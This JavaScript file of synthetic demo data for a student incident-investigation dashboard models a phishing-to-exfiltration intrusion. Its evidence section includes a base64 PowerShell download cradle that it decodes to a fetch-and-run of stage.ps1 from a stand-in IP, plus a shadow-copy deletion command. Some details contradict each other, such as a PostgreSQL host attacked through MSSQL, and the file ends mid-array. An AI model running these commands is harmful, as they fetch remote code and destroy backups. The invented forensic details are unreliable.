/**
 * Comprehensive Demonstration Data for:
 * AI-Powered Cybersecurity Incident Investigation and Attack-Path Reconstruction System
 * (EDI Academic Project)
 *
 * NOTE: All data is synthetic demonstration data designed to model real-world APT incident triage.
 */

export const DEMO_METADATA = {
  isDemonstration: true,
  projectTitle: "AI-Powered Cybersecurity Incident Investigation & Attack-Path Reconstruction",
  academicContext: "Third-Year BTech IT EDI Project",
  systemVersion: "v1.0.0-Demo",
  modelName: "CyberGraph-Reconstruct AI Engine v2.4",
  lastModelRetrain: "2026-10-10 18:30 UTC"
};

export const DASHBOARD_STATS = {
  totalAlertsProcessed: 142850,
  activeInvestigations: 7,
  highSeverityIncidents: 3,
  compromisedAssets: 5,
  attackPathsReconstructed: 4,
  aiConfidenceAvg: 94.2,
  meanTimeToDetect: "4.2 mins",
  systemHealth: "Operational (AI Core Active)"
};

export const RECENT_INVESTIGATIONS = [
  {
    id: "INC-2026-8842",
    title: "APT-29 Lateral Spearphish & DB Exfiltration",
    severity: "Critical",
    status: "Active Investigation",
    sourceIp: "198.51.100.45",
    rootAsset: "PC-01 (HR-Dept)",
    targetAsset: "DATABASE-PROD (VLAN 30)",
    detectedAt: "2026-10-11 02:41:18 UTC",
    leadInvestigator: "AI Agent + Om A.",
    confidence: 96.8,
    hopCount: 5,
    summary: "Spearphishing payload executed on HR endpoint, followed by Pass-the-Hash to PC-02, DCSync to SERVER-01, and exfiltration query on prod database."
  },
  {
    id: "INC-2026-8839",
    title: "Cobalt Strike Beacon via Kerberoasting",
    severity: "High",
    status: "Under Review",
    sourceIp: "203.0.113.88",
    rootAsset: "FIN-LAPTOP-04",
    targetAsset: "DC-PRIMARY",
    detectedAt: "2026-10-10 21:15:02 UTC",
    leadInvestigator: "SOC Analyst 2",
    confidence: 91.4,
    hopCount: 3,
    summary: "Suspicious SPN query requesting RC4 ticket followed by brute-force cracking attempts against MSSQL service account."
  },
  {
    id: "INC-2026-8820",
    title: "Log4Shell CVE-2021-44228 JNDI Outbound Probe",
    severity: "Medium",
    status: "Contained",
    sourceIp: "192.0.2.14",
    rootAsset: "WEB-FRONTEND-01",
    targetAsset: "LDAP-GATEWAY",
    detectedAt: "2026-10-10 14:02:49 UTC",
    leadInvestigator: "SOC Automation",
    confidence: 88.0,
    hopCount: 2,
    summary: "Obfuscated ${jndi:ldap://...} header payload blocked by WAF with correlated outbound callback attempt on port 1389."
  },
  {
    id: "INC-2026-8798",
    title: "Unusual Shadow Copy Deletion (Ransomware Prep)",
    severity: "Critical",
    status: "Contained",
    sourceIp: "10.0.1.55",
    rootAsset: "ENG-DESKTOP-12",
    targetAsset: "BACKUP-NAS-01",
    detectedAt: "2026-10-09 23:55:10 UTC",
    leadInvestigator: "SOC Analyst 1",
    confidence: 98.2,
    hopCount: 2,
    summary: "vssadmin.exe delete shadows /all /quiet executed from staging path; endpoint isolated before encryption."
  },
  {
    id: "INC-2026-8772",
    title: "Anomalous PowerShell DownloadCradle Ingress",
    severity: "Low",
    status: "Resolved",
    sourceIp: "198.51.100.99",
    rootAsset: "JUMPBOX-DEV",
    targetAsset: "JUMPBOX-DEV",
    detectedAt: "2026-10-08 11:20:14 UTC",
    leadInvestigator: "AI Auto-Triage",
    confidence: 84.5,
    hopCount: 1,
    summary: "Base64-encoded IWR command blocked by AMSI; flagged as verified test simulation artifact."
  }
];

// Highlighted Primary Incident Data: INC-2026-8842
export const PRIMARY_INCIDENT = {
  id: "INC-2026-8842",
  title: "AI-Reconstructed Attack Campaign: APT-29 Lateral Spearphish",
  severity: "Critical",
  startTime: "2026-10-11 01:14:00 UTC",
  detectionTime: "2026-10-11 02:41:18 UTC",
  duration: "1h 27m",
  totalLogsAnalyzed: 14208,
  correlatedEvents: 24,
  attackPathSequence: "Attacker (198.51.100.45) → PC-01 → PC-02 → SERVER-01 → DATABASE",
  compromiseAssessment: "Confirmed Data Breach with Persistence Mechanism Established"
};

// Attack Graph Nodes and Edges for vis-network
export const ATTACK_GRAPH_DATA = {
  nodes: [
    {
      id: "node-attacker",
      label: "Attacker\n198.51.100.45",
      shape: "box",
      color: { background: "#ff2a55", border: "#ff5e7e" },
      font: { color: "#ffffff", face: "JetBrains Mono", size: 14 },
      type: "External Threat",
      ip: "198.51.100.45",
      role: "C2 Controller / Attacker",
      riskScore: 100,
      tactic: "Initial Access (TA0001)",
      status: "Malicious Origin"
    },
    {
      id: "node-pc01",
      label: "PC-01\n10.0.1.15 (HR)",
      shape: "dot",
      size: 28,
      color: { background: "#ff4d6d", border: "#ffffff" },
      font: { color: "#00e5ff", face: "JetBrains Mono", size: 13 },
      type: "Workstation",
      ip: "10.0.1.15",
      role: "Client Endpoint (Initial Compromise)",
      riskScore: 92,
      tactic: "Execution & Persistence (TA0002, TA0003)",
      status: "Compromised (Beacon Active)"
    },
    {
      id: "node-pc02",
      label: "PC-02\n10.0.1.28 (Finance)",
      shape: "dot",
      size: 28,
      color: { background: "#ff7b00", border: "#ffffff" },
      font: { color: "#00e5ff", face: "JetBrains Mono", size: 13 },
      type: "Workstation",
      ip: "10.0.1.28",
      role: "Pivot Endpoint (Pass-The-Hash)",
      riskScore: 85,
      tactic: "Lateral Movement (TA0008)",
      status: "Compromised (Infected)"
    },
    {
      id: "node-server01",
      label: "SERVER-01\n10.0.2.5 (App/DC)",
      shape: "database",
      size: 32,
      color: { background: "#ff2a55", border: "#00e5ff" },
      font: { color: "#00e5ff", face: "JetBrains Mono", size: 13 },
      type: "Core Server",
      ip: "10.0.2.5",
      role: "Domain Controller / Central Server",
      riskScore: 96,
      tactic: "Privilege Escalation (TA0004)",
      status: "Elevated Compromise (SYSTEM Tokens)"
    },
    {
      id: "node-database",
      label: "DATABASE\n10.0.3.100 (PII)",
      shape: "cylinder",
      size: 36,
      color: { background: "#ff003b", border: "#ffb703" },
      font: { color: "#ffffff", face: "JetBrains Mono", size: 14, strokeWidth: 2, strokeColor: "#000" },
      type: "Database Cluster",
      ip: "10.0.3.100",
      role: "High-Value Target (Customer Records)",
      riskScore: 99,
      tactic: "Exfiltration (TA0010)",
      status: "Data Breach Target (Exfiltrated)"
    },
    // Auxiliary Network Nodes for realistic enterprise context
    {
      id: "node-firewall",
      label: "EDGE-FW-01\n192.168.1.1",
      shape: "diamond",
      size: 22,
      color: { background: "#3a86ff", border: "#60a5fa" },
      font: { color: "#94a3b8", face: "JetBrains Mono", size: 11 },
      type: "Security Appliance",
      ip: "192.168.1.1",
      role: "Perimeter Next-Gen Firewall",
      riskScore: 35,
      tactic: "Command and Control Detection",
      status: "Alert Generated"
    },
    {
      id: "node-mailgw",
      label: "MAIL-GW-01\n10.0.0.10",
      shape: "box",
      size: 20,
      color: { background: "#9d4edd", border: "#c77dff" },
      font: { color: "#94a3b8", face: "JetBrains Mono", size: 11 },
      type: "Mail Server",
      ip: "10.0.0.10",
      role: "Inbound Email Security Gateway",
      riskScore: 48,
      tactic: "Phishing Ingress Point",
      status: "Malicious Attachment Ingested"
    }
  ],
  edges: [
    // Main Attack Path
    {
      id: "e1",
      from: "node-attacker",
      to: "node-pc01",
      label: "1. Spearphish / C2 Reverse Shell",
      color: { color: "#ff2a55", highlight: "#ff0055" },
      width: 4,
      arrows: "to",
      dashes: false,
      protocol: "HTTPS / Port 443",
      timestamp: "01:14:02 UTC"
    },
    {
      id: "e2",
      from: "node-pc01",
      to: "node-pc02",
      label: "2. SMB Pass-the-Hash",
      color: { color: "#ff5e00", highlight: "#ff7b00" },
      width: 4,
      arrows: "to",
      protocol: "SMB / Port 445",
      timestamp: "01:38:40 UTC"
    },
    {
      id: "e3",
      from: "node-pc02",
      to: "node-server01",
      label: "3. WinRM Privilege Escalation",
      color: { color: "#ff2a55", highlight: "#ff0055" },
      width: 4,
      arrows: "to",
      protocol: "WinRM / Port 5985",
      timestamp: "02:05:12 UTC"
    },
    {
      id: "e4",
      from: "node-server01",
      to: "node-database",
      label: "4. SQL Dump & Exfiltration",
      color: { color: "#ff003b", highlight: "#ff003b" },
      width: 5,
      arrows: "to",
      protocol: "TDS / Port 1433",
      timestamp: "02:33:45 UTC"
    },
    // Auxiliary telemetry connections
    {
      id: "e5",
      from: "node-attacker",
      to: "node-mailgw",
      label: "Delivery",
      color: { color: "#556987" },
      width: 1,
      arrows: "to",
      dashes: true,
      protocol: "SMTP / Port 25",
      timestamp: "01:05:00 UTC"
    },
    {
      id: "e6",
      from: "node-mailgw",
      to: "node-pc01",
      label: "Lure Delivered",
      color: { color: "#556987" },
      width: 1,
      arrows: "to",
      dashes: true,
      protocol: "IMAP",
      timestamp: "01:10:15 UTC"
    },
    {
      id: "e7",
      from: "node-pc01",
      to: "node-firewall",
      label: "Egress C2 Beacon",
      color: { color: "#3a86ff" },
      width: 1.5,
      arrows: "to",
      dashes: [5, 5],
      protocol: "TLS 1.3 Outbound",
      timestamp: "01:16:00 UTC"
    }
  ]
};

// Detailed Ordered Steps for Attack-Path Reconstruction View
export const ORDERED_ATTACK_PATH = [
  {
    stepNumber: 1,
    source: "Attacker (198.51.100.45)",
    target: "PC-01 (10.0.1.15)",
    action: "Initial Infiltration & Spearphishing Weaponization",
    technique: "T1566.001 - Spearphishing Attachment",
    mitreTactic: "Initial Access",
    protocol: "HTTPS / SMTP",
    timestamp: "2026-10-11 01:14:02 UTC",
    aiConfidence: 98.4,
    description: "Weaponized macro invoice document opened in Outlook. Dropped staged payload 'svc_updater.exe' spawning powershell.exe hidden beacon to external C2 (198.51.100.45:443).",
    evidenceId: "EVD-001",
    anomalyIndicators: [
      "Process spawn of powershell.exe with -EncodedCommand by outlook.exe",
      "Direct outbound IP connection bypassing local DNS resolution",
      "Entropy score of payload: 7.91 (Packed / Encrypted)"
    ],
    blastRadius: "Low (Contained to HR Subnet at this stage)"
  },
  {
    stepNumber: 2,
    source: "PC-01 (10.0.1.15)",
    target: "PC-02 (10.0.1.28)",
    action: "Internal Reconnaissance & Lateral Movement via Pass-The-Hash",
    technique: "T1550.002 - Use Alternate Authentication: Pass the Hash",
    mitreTactic: "Lateral Movement",
    protocol: "SMB (Port 445)",
    timestamp: "2026-10-11 01:38:40 UTC",
    aiConfidence: 94.7,
    description: "Dumping LSASS memory on PC-01 leaked local administrator NTLM hashes. Attacker replayed hashes across SMB to gain remote administrative session on finance machine PC-02.",
    evidenceId: "EVD-002",
    anomalyIndicators: [
      "Event ID 4624 (Logon Type 3) using NTLM authentication without Kerberos",
      "Procdump/Mimikatz signature detected accessing lsass.exe process handle",
      "Off-hours network share mounting across HR to Finance subnet"
    ],
    blastRadius: "Medium (Corporate Workstation VLAN compromised)"
  },
  {
    stepNumber: 3,
    source: "PC-02 (10.0.1.28)",
    target: "SERVER-01 (10.0.2.5)",
    action: "Domain Privilege Escalation & Admin Ticket Injection",
    technique: "T1003.006 - OS Credential Dumping: DCSync / Kerberoasting",
    mitreTactic: "Privilege Escalation",
    protocol: "WinRM (Port 5985) / RPC",
    timestamp: "2026-10-11 02:05:12 UTC",
    aiConfidence: 96.1,
    description: "Leveraged finance workstation privileges to initiate remote WinRM session to SERVER-01. Invoked DRSUAPI replication requests to perform DCSync and forge a Golden Ticket.",
    evidenceId: "EVD-003",
    anomalyIndicators: [
      "DsGetNcChanges requested by non-domain controller machine (PC-02)",
      "Anomalous Kerberos TGS request with RC4 encryption (Event 4769)",
      "Creation of rogue service 'WinDefSvcMock' on SERVER-01"
    ],
    blastRadius: "High (Domain Controller access achieved)"
  },
  {
    stepNumber: 4,
    source: "SERVER-01 (10.0.2.5)",
    target: "DATABASE-PROD (10.0.3.100)",
    action: "Critical Asset Infiltration & Database Schema Enumeration",
    technique: "T1078.002 - Valid Accounts: Domain Accounts",
    mitreTactic: "Discovery & Collection",
    protocol: "TDS / MS-SQL (Port 1433)",
    timestamp: "2026-10-11 02:22:30 UTC",
    aiConfidence: 93.9,
    description: "Using hijacked sa/db_owner credentials, injected automated bulk export query targeting sensitive schemas (customers, credit_tokens, pii_vault).",
    evidenceId: "EVD-004",
    anomalyIndicators: [
      "Direct MSSQL query from domain controller instead of application server",
      "Volume spike: 4.8 GB compressed archive staged in C:\\Temp\\backup.cab",
      "xp_cmdshell invoked to prepare exfiltration staging container"
    ],
    blastRadius: "Critical (Production Database compromised)"
  },
  {
    stepNumber: 5,
    source: "DATABASE-PROD (10.0.3.100)",
    target: "Attacker C2 (198.51.100.45)",
    action: "Exfiltration Over Encrypted Outbound Channel",
    technique: "T1048.003 - Exfiltration Over Alternative Protocol",
    mitreTactic: "Exfiltration",
    protocol: "HTTPS (Port 443) / Channeled via SERVER-01",
    timestamp: "2026-10-11 02:33:45 UTC",
    aiConfidence: 97.5,
    description: "Segmented transfer of encrypted 4.8 GB archive via multi-part POST requests to remote drop server 198.51.100.45 disguised as routine telemetry.",
    evidenceId: "EVD-005",
    anomalyIndicators: [
      "Outbound transfer burst exceeding historical baseline by 4,200%",
      "JA3 TLS client fingerprint matches known Cobalt Strike Malleable C2 profile",
      "Destination IP flagged on AlienVault OTX and AbuseIPDB as malicious bulletproof host"
    ],
    blastRadius: "Catastrophic (Regulated Customer Data Exfiltrated)"
  }
];

// Chronological Event Timeline
export const TIMELINE_EVENTS = [
  {
    id: "evt-01",
    timestamp: "2026-10-11 01:05:18 UTC",
    asset: "MAIL-GW-01",
    eventType: "Inbound Email",
    category: "Ingress",
    severity: "Low",
    sourceIp: "198.51.100.45",
    destIp: "10.0.0.10",
    summary: "Suspicious invoice email with attached zip 'INVOICE_OCT2026_Q3.pdf.exe' bypassed static hash lookup.",
    mitre: "T1566.001",
    logSource: "MailSecurity Gateway",
    analystFlag: false
  },
  {
    id: "evt-02",
    timestamp: "2026-10-11 01:14:02 UTC",
    asset: "PC-01",
    eventType: "Process Creation",
    category: "Execution",
    severity: "Critical",
    sourceIp: "10.0.1.15",
    destIp: "198.51.100.45",
    summary: "Sysmon Event 1: powershell.exe spawned with hidden window and base64 encoded download string.",
    mitre: "T1059.001",
    logSource: "Sysmon-Endpoint",
    analystFlag: true
  },
  {
    id: "evt-03",
    timestamp: "2026-10-11 01:16:35 UTC",
    asset: "PC-01",
    eventType: "Network Connection",
    category: "Command & Control",
    severity: "High",
    sourceIp: "10.0.1.15",
    destIp: "198.51.100.45",
    summary: "Persistent HTTPS beaconing established at regular 45-second jitter intervals on port 443.",
    mitre: "T1071.001",
    logSource: "Zeek Network Monitor",
    analystFlag: true
  },
  {
    id: "evt-04",
    timestamp: "2026-10-11 01:29:10 UTC",
    asset: "PC-01",
    eventType: "LSASS Access",
    category: "Credential Access",
    severity: "Critical",
    sourceIp: "10.0.1.15",
    destIp: "10.0.1.15",
    summary: "Process Access Event 10: svchost_fake.exe opened lsass.exe with PROCESS_VM_READ permissions.",
    mitre: "T1003.001",
    logSource: "Sysmon-Endpoint",
    analystFlag: true
  },
  {
    id: "evt-05",
    timestamp: "2026-10-11 01:38:40 UTC",
    asset: "PC-02",
    eventType: "Remote SMB Logon",
    category: "Lateral Movement",
    severity: "High",
    sourceIp: "10.0.1.15",
    destIp: "10.0.1.28",
    summary: "Security Event 4624: Logon Type 3 (Network) with NTLM authentication using hash of local admin.",
    mitre: "T1550.002",
    logSource: "Windows Security",
    analystFlag: true
  },
  {
    id: "evt-06",
    timestamp: "2026-10-11 01:45:00 UTC",
    asset: "PC-02",
    eventType: "Service Installation",
    category: "Persistence",
    severity: "High",
    sourceIp: "10.0.1.15",
    destIp: "10.0.1.28",
    summary: "System Event 7045: New service 'WinHostSvc' installed with binary path pointing to rundll32 proxy.",
    mitre: "T1543.003",
    logSource: "Windows System",
    analystFlag: false
  },
  {
    id: "evt-07",
    timestamp: "2026-10-11 02:05:12 UTC",
    asset: "SERVER-01",
    eventType: "WinRM Remote Session",
    category: "Privilege Escalation",
    severity: "Critical",
    sourceIp: "10.0.1.28",
    destIp: "10.0.2.5",
    summary: "WinRM remote execution invoked wmic.exe process call create with SYSTEM impersonation token.",
    mitre: "T1021.006",
    logSource: "WinRM-Operational",
    analystFlag: true
  },
  {
    id: "evt-08",
    timestamp: "2026-10-11 02:18:04 UTC",
    asset: "SERVER-01",
    eventType: "DCSync Directory Query",
    category: "Credential Dumping",
    severity: "Critical",
    sourceIp: "10.0.2.5",
    destIp: "10.0.2.5",
    summary: "Replication request for krbtgt secret key over RPC protocol without replica authorization.",
    mitre: "T1003.006",
    logSource: "ActiveDirectory Audit",
    analystFlag: true
  },
  {
    id: "evt-09",
    timestamp: "2026-10-11 02:22:30 UTC",
    asset: "DATABASE-PROD",
    eventType: "Database Schema Query",
    category: "Discovery",
    severity: "High",
    sourceIp: "10.0.2.5",
    destIp: "10.0.3.100",
    summary: "T-SQL SELECT * INTO OUTFILE executed against Customer_Master and PII_Credentials tables.",
    mitre: "T1087.002",
    logSource: "MS-SQL Audit Log",
    analystFlag: true
  },
  {
    id: "evt-10",
    timestamp: "2026-10-11 02:33:45 UTC",
    asset: "DATABASE-PROD",
    eventType: "Outbound Data Burst",
    category: "Exfiltration",
    severity: "Critical",
    sourceIp: "10.0.3.100",
    destIp: "198.51.100.45",
    summary: "Suricata Alert: ET POLICY Suspicious High-Volume SSL Tunnel Outbound (4,812,940 KB transfer).",
    mitre: "T1048.003",
    logSource: "Suricata NIDS",
    analystFlag: true
  },
  {
    id: "evt-11",
    timestamp: "2026-10-11 02:41:18 UTC",
    asset: "SIEM-CORE",
    eventType: "AI Graph Correlation",
    category: "Detection Alert",
    severity: "Critical",
    sourceIp: "Multi-Source",
    destIp: "SOC-Console",
    summary: "CyberTrace AI reconstructed 5-hop attack path with 96.8% confidence score. Autonomous incident opened.",
    mitre: "TA0040 - Impact",
    logSource: "CyberTrace AI Engine",
    analystFlag: true
  }
];

// Evidence & Explainable AI Data
export const EVIDENCE_EXPLANATIONS = [
  {
    id: "EVD-001",
    title: "Suspicious Process Execution & Beacon Genesis",
    asset: "PC-01 (10.0.1.15)",
    timestamp: "2026-10-11 01:14:02 UTC",
    severity: "Critical",
    confidence: 98.4,
    rawLog: `EventID: 1 | Provider: Microsoft-Windows-Sysmon
UtcTime: 2026-10-11 01:14:02.148
ProcessGuid: {A27E01-9F12-4011-B550}
ProcessId: 4892
Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe
CommandLine: "powershell.exe" -nop -w hidden -e aQBlAHgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABpAGUAbgB0ACkALgBkAG8AdwBuAGwAbwBhAGQAcwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwAxADkAOAAuADUAMQAuADEAMAAwAC4ANAA1AC8AcwB0AGEAZwBlAC4AcABzADEAJwApAA==
ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE
ParentCommandLine: "OUTLOOK.EXE"
CurrentDirectory: C:\\Users\\jdoe\\AppData\\Local\\Temp\\
User: DOMAIN\\jdoe`,
    aiExplanation: {
      headline: "Unusual Child Process Spawning from Mail Client with Obfuscated Payload",
      whyFlagged: [
        "Parent-child process deviation: OUTLOOK.EXE spawning PowerShell is statistically present in <0.02% of baseline enterprise activity.",
        "Payload analysis: Decoded base64 reveals 'iex (new-object net.webclient).downloadstring('https://198.51.100.45/stage.ps1')' pointing directly to an unindexed foreign IP address.",
        "Execution flags (-nop -w hidden) explicitly attempt to evade user interface detection.",
        "Isolated Forest anomaly score: 0.94 / 1.0 (Critical Outlier)."
      ],
      heuristicScores: {
        parentChildAnomaly: "99%",
        commandObfuscation: "97%",
        ipReputationBadness: "98%",
        endpointPrivilegeRisk: "82%"
      },
      mitreMapping: "T1059.001 (PowerShell), T1566.001 (Spearphishing Attachment)",
      recommendedAction: "Immediately revoke session tokens for DOMAIN\\jdoe and trigger host network containment on PC-01."
    }
  },
  {
    id: "EVD-002",
    title: "Pass-The-Hash Lateral SMB Ingress",
    asset: "PC-02 (10.0.1.28)",
    timestamp: "2026-10-11 01:38:40 UTC",
    severity: "High",
    confidence: 94.7,
    rawLog: `EventID: 4624 | Provider: Microsoft-Windows-Security-Auditing
Date: 2026-10-11 01:38:40
Task: Logon
Level: Information
Keywords: Audit Success
TargetUserName: Administrator
TargetDomainName: WORKGROUP
LogonType: 3
LogonProcessName: NtLmSsp
AuthenticationPackageName: NTLM
WorkstationName: PC-01
SourceNetworkAddress: 10.0.1.15
SourcePort: 52184
PackageName: NTLM V2
KeyLength: 128`,
    aiExplanation: {
      headline: "Replayed NTLM Credentials for Inter-Workstation Network Logon",
      whyFlagged: [
        "Network Logon Type 3 from peer workstation (PC-01) without corresponding Kerberos ticket request.",
        "Local Administrator account reused across endpoints (Anti-pattern violation of Microsoft LAPS).",
        "Temporal correlation: Occurred 24 minutes after credential dumping telemetry on source endpoint 10.0.1.15."
      ],
      heuristicScores: {
        ntlmOverSmbRisk: "92%",
        peerToPeerUnusualness: "95%",
        accountPrivilegeTier: "90%"
      },
      mitreMapping: "T1550.002 (Pass the Hash), T1021.002 (SMB/Windows Admin Shares)",
      recommendedAction: "Enforce SMB signing and enable Remote Credential Guard to prevent memory harvesting."
    }
  },
  {
    id: "EVD-003",
    title: "DCSync Non-DC Replication Privilege Escalation",
    asset: "SERVER-01 (10.0.2.5)",
    timestamp: "2026-10-11 02:18:04 UTC",
    severity: "Critical",
    confidence: 96.1,
    rawLog: `EventID: 4662 | Provider: Microsoft-Windows-Security-Auditing
Date: 2026-10-11 02:18:04
ObjectServer: DS
ObjectType: {bf967953-0de6-11d0-a285-00aa003049e2}
ObjectName: DC=corp,DC=internal
Properties: {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2} (DS-Replication-Get-Changes-All)
AccessMask: 0x100
SubjectUserSid: S-1-5-21-39482910-1002
SubjectUserName: svc_backup
SubjectDomainName: CORP`,
    aiExplanation: {
      headline: "Anomalous Directory Replication Rights Invoked by Service Account",
      whyFlagged: [
        "The GUID '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' represents DS-Replication-Get-Changes-All, the canonical signature for Mimikatz lsadump::dcsync.",
        "Replication origin requested by non-DC host context using compromised service account credentials.",
        "Permits offline recovery of KRBTGT password hash, enabling Golden Ticket forgery across entire Active Directory forest."
      ],
      heuristicScores: {
        dcsyncSignatureConfidence: "99%",
        privilegeElevationAbuse: "96%",
        serviceAccountCompromise: "94%"
      },
      mitreMapping: "T1003.006 (DCSync), TA0004 (Privilege Escalation)",
      recommendedAction: "Reset the KRBTGT account password twice and audit all accounts with Extended Right replication privileges."
    }
  },
  {
    id: "EVD-004",
    title: "High-Volume Encrypted Exfiltration Burst",
    asset: "DATABASE-PROD (10.0.3.100)",
    timestamp: "2026-10-11 02:33:45 UTC",
    severity: "Critical",
    confidence: 97.5,
    rawLog: `Alert: [1:2024819:4] ET POLICY Suspicious Outbound Bulk Data Transfer
Flow: 10.0.3.100:49812 -> 198.51.100.45:443
Protocol: TCP/TLS 1.3
BytesSent: 5046297600 (4.81 GB)
Duration: 342 seconds
TLS SNI: c2-update-vault.ddns.net
JA3: 771,49195-49199-49196-49200-52393-52392,0-23-65281-10-11-35-16,29-23-24,0
ThreatReputation: Malicious C2 Dropzone`,
    aiExplanation: {
      headline: "Massive Asymmetric Outbound Traffic to Known Adversary IP",
      whyFlagged: [
        "DATABASE-PROD has zero legitimate direct Internet routing privileges in the network policy architecture.",
        "4.81 GB payload transferred within 5.7 minutes, matching expected size of compressed customer database dump.",
        "TLS SNI domain 'c2-update-vault.ddns.net' registered less than 48 hours prior to the incident."
      ],
      heuristicScores: {
        trafficVolumeAnomaly: "99%",
        zeroEgressPolicyViolation: "100%",
        c2ReputationScore: "98%"
      },
      mitreMapping: "T1048.003 (Exfiltration Over Alternative Protocol), T1041 (Exfiltration Over C2)",
      recommendedAction: "Hard-block 198.51.100.45 on boundary firewall, terminate active TCP connection states, and initiate breach regulatory notification protocol."
    }
  }
];

// Risky Assets Inventory
export const RISKY_ASSETS = [
  {
    id: "AST-01",
    hostname: "DATABASE-PROD",
    ip: "10.0.3.100",
    subnet: "VLAN 30 (Data Tier)",
    os: "Ubuntu 22.04 LTS / PostgreSQL 15",
    role: "Database Cluster (Customer PII)",
    riskScore: 99,
    status: "Compromised (Exfiltrated)",
    severity: "Critical",
    activeIncidents: 1,
    detectedVulnerabilities: ["CVE-2023-32315", "CVE-2022-29361"],
    containmentState: "VLAN Egress Severed",
    recommendedAction: "Preserve memory dump, snapshot volume, conduct forensic verification."
  },
  {
    id: "AST-02",
    hostname: "SERVER-01",
    ip: "10.0.2.5",
    subnet: "VLAN 20 (Server Core)",
    os: "Windows Server 2022 Datacenter",
    role: "Primary Domain Controller / Auth Server",
    riskScore: 96,
    status: "Compromised (SYSTEM Token)",
    severity: "Critical",
    activeIncidents: 2,
    detectedVulnerabilities: ["CVE-2021-34527 (PrintNightmare)", "CVE-2020-1472 (Zerologon)"],
    containmentState: "Isolated from Internet; Internal RPC Audited",
    recommendedAction: "Force Kerberos ticket revocation, roll back unauthorized services, cycle admin passwords."
  },
  {
    id: "AST-03",
    hostname: "PC-01",
    ip: "10.0.1.15",
    subnet: "VLAN 10 (Workstations)",
    os: "Windows 11 Pro 23H2",
    role: "HR Dept Workstation (Patient Zero)",
    riskScore: 92,
    status: "Infected (Beacon Active)",
    severity: "Critical",
    activeIncidents: 1,
    detectedVulnerabilities: ["CVE-2023-38831", "Unpatched Office Macros"],
    containmentState: "Quarantined via EDR",
    recommendedAction: "Reimage OS from baseline golden image after memory capture."
  },
  {
    id: "AST-04",
    hostname: "PC-02",
    ip: "10.0.1.28",
    subnet: "VLAN 10 (Workstations)",
    os: "Windows 11 Pro 23H2",
    role: "Finance Dept Workstation (Pivot Node)",
    riskScore: 85,
    status: "Compromised (Lateral Pivot)",
    severity: "High",
    activeIncidents: 1,
    detectedVulnerabilities: ["CVE-2022-30190 (Follina)", "Cached NTLM Creds"],
    containmentState: "Quarantined via EDR",
    recommendedAction: "Flush cached credentials and perform deep endpoint malware scan."
  },
  {
    id: "AST-05",
    hostname: "FIN-LAPTOP-04",
    ip: "10.0.1.44",
    subnet: "VLAN 10 (Workstations)",
    os: "macOS Sonoma 14.5",
    role: "Executive Finance Laptop",
    riskScore: 68,
    status: "Suspicious Activity",
    severity: "Medium",
    activeIncidents: 1,
    detectedVulnerabilities: ["CVE-2024-27804"],
    containmentState: "Monitoring Enhanced",
    recommendedAction: "Rotate corporate SSO certificate and review active session tokens."
  },
  {
    id: "AST-06",
    hostname: "MAIL-GW-01",
    ip: "10.0.0.10",
    subnet: "DMZ (Perimeter)",
    os: "Debian 12 / Postfix + Amavis",
    role: "Inbound Email Gateway",
    riskScore: 48,
    status: "Lure Ingress Detected",
    severity: "Medium",
    activeIncidents: 1,
    detectedVulnerabilities: ["Outdated SpamAssassin rule set"],
    containmentState: "Rules Updated",
    recommendedAction: "Block sender domain and submit weaponized payload hash to Threat Intel feed."
  },
  {
    id: "AST-07",
    hostname: "EDGE-FW-01",
    ip: "192.168.1.1",
    subnet: "Perimeter",
    os: "FortiOS 7.4.2",
    role: "Next-Gen Enterprise Firewall",
    riskScore: 35,
    status: "Operational",
    severity: "Low",
    activeIncidents: 0,
    detectedVulnerabilities: ["None pending"],
    containmentState: "Blacklist Synchronized",
    recommendedAction: "Synchronize threat intelligence IOC feeds every 15 minutes."
  }
];

// Sample Incident Report Data for preview & export
export const SAMPLE_REPORT = {
  incidentId: "INC-2026-8842",
  title: "Incident Triage & Forensic Reconstruction Report",
  classification: "CONFIDENTIAL // EDI ACADEMIC PROTOTYPE",
  generatedDate: "2026-10-11T13:45:00Z",
  investigator: "Om Awate (Lead Student Investigator)",
  supervisor: "Department of Information Technology, BTech EDI Committee",
  summary: `On 2026-10-11 at 02:41:18 UTC, CyberTrace AI detected a multi-stage intrusion sequence targeting internal enterprise systems. An external adversary (198.51.100.45) established initial access on PC-01 via a spearphishing macro lure, pivoted across the internal workstation VLAN using NTLM Pass-the-Hash onto PC-02, escalated privileges to SYSTEM on Domain Controller SERVER-01 via DCSync replication rights abuse, and successfully staged and exfiltrated 4.8 GB of sensitive customer database records from DATABASE-PROD.`,
  keyFindings: [
    "5 distinct attack hops reconstructed with an overall AI confidence score of 96.8%.",
    "Time from initial infiltration to database exfiltration: 1 hour, 19 minutes, 43 seconds.",
    "Root cause: Unsanitized macro execution in HR workstation environment coupled with shared local administrator NTLM hashes.",
    "Exfiltration payload: 4.8 GB compressed archive containing customer PII tables.",
    "Containment status: Host isolation commands dispatched to EDR agents for PC-01, PC-02, and SERVER-01; border firewall rule dropped outbound traffic to 198.51.100.45."
  ],
  iocs: {
    ipAddresses: [
      { ip: "198.51.100.45", role: "Primary Command & Control / Dropzone", country: "Anonymous Proxy / Tor Exit" },
      { ip: "203.0.113.88", role: "Secondary Staging IP", country: "Commercial VPS" }
    ],
    fileHashes: [
      { filename: "INVOICE_OCT2026_Q3.pdf.exe", sha256: "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855", type: "Stager" },
      { filename: "svc_updater.exe", sha256: "a6c221cfb9b81e4b85c98d63a8931109a1a89c933907c082333069c9b19e7cfc", type: "Cobalt Strike Beacon" },
      { filename: "backup.cab", sha256: "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08", type: "Exfiltrated DB Dump" }
    ],
    mitreTactics: [
      { id: "T1566.001", name: "Spearphishing Attachment", phase: "Initial Access" },
      { id: "T1059.001", name: "PowerShell Scripting", phase: "Execution" },
      { id: "T1550.002", name: "Pass the Hash", phase: "Lateral Movement" },
      { id: "T1003.006", name: "DCSync Credential Dumping", phase: "Privilege Escalation" },
      { id: "T1048.003", name: "Exfiltration Over Alternative Protocol", phase: "Exfiltration" }
    ]
  },
  remediationPlan: [
